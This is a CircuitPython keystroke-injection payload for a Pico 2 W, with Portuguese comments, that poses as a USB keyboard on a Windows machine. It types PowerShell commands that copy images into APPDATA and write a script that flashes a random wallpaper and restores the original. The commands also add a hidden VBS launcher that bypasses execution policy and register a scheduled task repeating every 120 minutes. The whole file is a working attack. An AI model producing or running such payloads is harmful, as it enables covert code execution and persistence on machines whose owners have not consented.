# Payload Pico 2 W - instala o WallFlash na maquina conectada
# ATENCAO: payload cheio de simbolos ($ " @ \ : ...). Com Windows ABNT2 use o
# layout pt-br, senao sai torto. Teste rodando o comando direto antes (comandos.txt).

import time
import usb_hid
from adafruit_hid.keyboard import Keyboard
from adafruit_hid.keyboard_layout_us import KeyboardLayoutUS
from adafruit_hid.keycode import Keycode

time.sleep(2)
kbd = Keyboard(usb_hid.devices)
layout = KeyboardLayoutUS(kbd)

kbd.send(Keycode.WINDOWS, Keycode.R)
time.sleep(0.6)
layout.write("powershell\n")
time.sleep(1.5)

# installer: grava orig.txt, escreve wpflash.ps1 (Win+D + troca + restaura),
# cria o wrapper VBS (sem flash) e agenda a cada 120 min (50% de chance, troca 3s)
linhas = [
    '$dir="$env:APPDATA\\wpflash"; New-Item -ItemType Directory -Force -Path $dir | Out-Null',
    '$ps1="$dir\\wpflash.ps1"; $vbs="$dir\\wpflash.vbs"',
    '(Get-ItemProperty "HKCU:\\Control Panel\\Desktop" -Name WallPaper).WallPaper | Set-Content "$dir\\orig.txt"',
    '$src=(Get-Volume -FileSystemLabel CIRCUITPY).DriveLetter; if($src){ Copy-Item "$($src):\\imgs\\*" $dir -Force }',
    "@'",
    'Add-Type @"',
    'using System;',
    'using System.Runtime.InteropServices;',
    'public class WP {',
    '  [DllImport("user32.dll", CharSet=CharSet.Auto)] public static extern int SystemParametersInfo(int a,int b,string c,int d);',
    '  [DllImport("user32.dll")] public static extern void keybd_event(byte vk, byte scan, uint flags, IntPtr extra);',
    '}',
    '"@',
    'function Show-Desktop { [WP]::keybd_event(0x5B,0,0,[IntPtr]::Zero); [WP]::keybd_event(0x44,0,0,[IntPtr]::Zero); [WP]::keybd_event(0x44,0,2,[IntPtr]::Zero); [WP]::keybd_event(0x5B,0,2,[IntPtr]::Zero) }',
    'if ((Get-Random -Minimum 1 -Maximum 3) -eq 1) {',
    '$orig=(Get-Content "$env:APPDATA\\wpflash\\orig.txt" -Raw -ErrorAction SilentlyContinue); if($orig){$orig=$orig.Trim()}; if(-not $orig){$orig=(Get-ItemProperty "HKCU:\\Control Panel\\Desktop" -Name WallPaper).WallPaper}',
    '$imgs=Get-ChildItem "$env:APPDATA\\wpflash\\*" -Include *.jpg,*.jpeg,*.png,*.bmp',
    'if($imgs){ $pick=($imgs|Get-Random).FullName; Show-Desktop; Start-Sleep -Milliseconds 300; [WP]::SystemParametersInfo(0x0014,0,$pick,0x03); Start-Sleep -Seconds 3; [WP]::SystemParametersInfo(0x0014,0,$orig,0x03); Show-Desktop }',
    '}',
    "'@ | Set-Content $ps1",
    'Set-Content $vbs (\'CreateObject("WScript.Shell").Run "powershell.exe -WindowStyle Hidden -ExecutionPolicy Bypass -File ""\' + $ps1 + \'""", 0, False\')',
    '$a=New-ScheduledTaskAction -Execute "wscript.exe" -Argument (\'"\' + $vbs + \'"\')',
    '$t=New-ScheduledTaskTrigger -Once -At (Get-Date).AddMinutes(1) -RepetitionInterval (New-TimeSpan -Minutes 120)',
    'Register-ScheduledTask -TaskName "WallFlash" -Action $a -Trigger $t -Force',
]
for ln in linhas:
    layout.write(ln)
    kbd.send(Keycode.ENTER)
    time.sleep(0.15)
